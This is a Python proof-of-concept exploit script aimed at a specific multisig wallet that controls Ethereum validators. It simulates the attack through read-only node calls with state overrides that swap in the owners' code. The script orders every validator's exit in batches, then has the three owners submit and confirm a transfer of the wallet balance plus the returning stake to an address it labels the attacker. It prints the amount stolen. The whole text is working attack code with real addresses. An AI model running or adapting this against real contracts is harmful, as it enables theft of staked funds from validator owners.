# orders the exit of every active validator of 0x51b4096d, 100 at a time, each run from the state of block 26,738,500; read-only calls
import sys;sys.path.insert(0,'/tmp/w14/pos')
from lib import *
W='0x51b4096d4bde1b883f6d6ca3b1b7eb54dc20b913';O=['0xeeaa4ad17a761e42dde9260814979d5443737316','0x42111b47c4f1f42f9532aeff3b6166e2bf0cf31d','0x402c560c69dfabb8fb261f78ed059ce9d6a699a4'];SYS='0x'+'f'*39+'e';F='0x602036038060206000376000600082600060006000355af13d600060003e6025573d6000fd5b3d6000f3'
C=json.load(open('OldRun.json'))['deployedBytecode']['object'];P=open('51b4096d.bin','rb').read();N=len(P)//48;K=100;n=0
def go(o,p): return rr('eth_call',[{'to':SYS,'data':'0x'+cd('run(address,address[],bytes)',['address','address[]','bytes'],[W,o,p]).hex(),'gas':hex(400000000)},B,{SYS:{'code':C},**{a:{'code':F} for a in O}}])
r=go(O[:2],P[:48]);print('two owners, one validator: requests passed on:',len(decode(['bytes'],bytes.fromhex(r[2:]))[0])//76,flush=True)
for i in range(0,N,K):
    p=P[48*i:48*(i+K)];r=go(O,p);g=decode(['bytes'],bytes.fromhex(r[2:]))[0];w=b''.join(bytes.fromhex(W[2:])+p[j:j+48]+bytes(8) for j in range(0,len(p),48));assert g==w,i;n+=len(g)//76
    if i%1000==0: print('validators',i+1,'to',i+len(p)//48,': every request passed on, in order',flush=True)
print('three owners: exits ordered',n,'of',N,flush=True)
b=I(bytes.fromhex(rr('eth_getBalance',[W,B])[2:].rjust(64,'0')));st=210572114384792*10**9
ME='0xfeb1312cb39018ec31676b3b873e8fe98e86bb4c'
f=lambda o,d:(o,True,bytes(12)+bytes.fromhex(W[2:])+d);idn=I(bytes.fromhex(rr('eth_call',[{'to':W,'data':'0x'+sel('transactionCount()').hex()},B])[2:]))
L=[f(O[0],cd('submitTransaction(address,uint256,bytes)',['address','uint256','bytes'],[ME,b+st,b''])),f(O[1],cd('confirmTransaction(uint256)',['uint256'],[idn])),f(O[2],cd('confirmTransaction(uint256)',['uint256'],[idn])),(MC,True,cd('getEthBalance(address)',['address'],[ME]))]
r=rr('eth_call',[{'to':MC,'data':'0x82ad56cb'+encode(['(address,bool,bytes)[]'],[L]).hex()},B,{**{a:{'code':F} for a in O},W:{'balance':hex(b+st)}}]);x=decode(['(bool,bytes)[]'],bytes.fromhex(r[2:]))[0]
print('held before, ETH',b/1e18);print('staked, ETH',st/1e18);print('sent to the attacker once the stake has arrived, ETH',I(x[3][1])/1e18);assert I(x[3][1])==b+st;print('DONE')
